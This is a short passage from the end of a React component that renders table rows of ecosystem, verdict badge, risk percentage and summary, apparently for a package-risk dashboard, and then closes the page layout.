                          <td>{a.ecosystem}</td>
                          <td><span className={verdictBadgeClass(a.verdict)}>{a.verdict}</span></td>
                          <td className="mono">{pct(a.overall_risk)}</td>
                          <td style={{ fontSize: 12, color: 'var(--text-secondary)' }}>{a.summary}</td>
                        </tr>
                      ))}
                    </tbody>
                  </table>
                </div>
              </div>
            </>
          )}
        </main>
      </div>
    </div>
  )
}
